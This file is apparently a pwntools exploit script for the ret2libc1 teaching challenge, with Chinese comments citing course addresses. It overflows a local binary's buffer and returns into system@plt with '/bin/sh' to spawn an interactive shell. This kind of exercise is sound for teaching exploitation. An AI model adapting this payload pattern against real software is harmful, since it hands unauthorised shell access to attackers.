#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc1: 程序里有 system@plt 和 "/bin/sh"，伪造 system 的 cdecl 栈帧。

进入 system 时:
    [esp]   = system 的返回地址（随便填）
    [esp+4] = system 的参数 = "/bin/sh"

课件地址:
    system@plt  0x08048460
    "/bin/sh"   0x08048720

TODO:
  1. checksec: NX enabled, No PIE。
  2. ROPgadget --string "/bin/sh" 确认字符串地址。
  3. 换二进制后重新找 PLT 地址。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc1')

SYSTEM_PLT = 0x08048460
BINSH      = 0x08048720
OFFSET     = 0x6c + 4


def main():
    payload  = b'A' * OFFSET
    payload += p32(SYSTEM_PLT)
    payload += p32(0xdeadbeef)     # system 的假返回地址
    payload += p32(BINSH)          # system 的参数

    sh = process(BIN)
    sh.sendline(payload)
    sh.interactive()


if __name__ == '__main__':
    main()
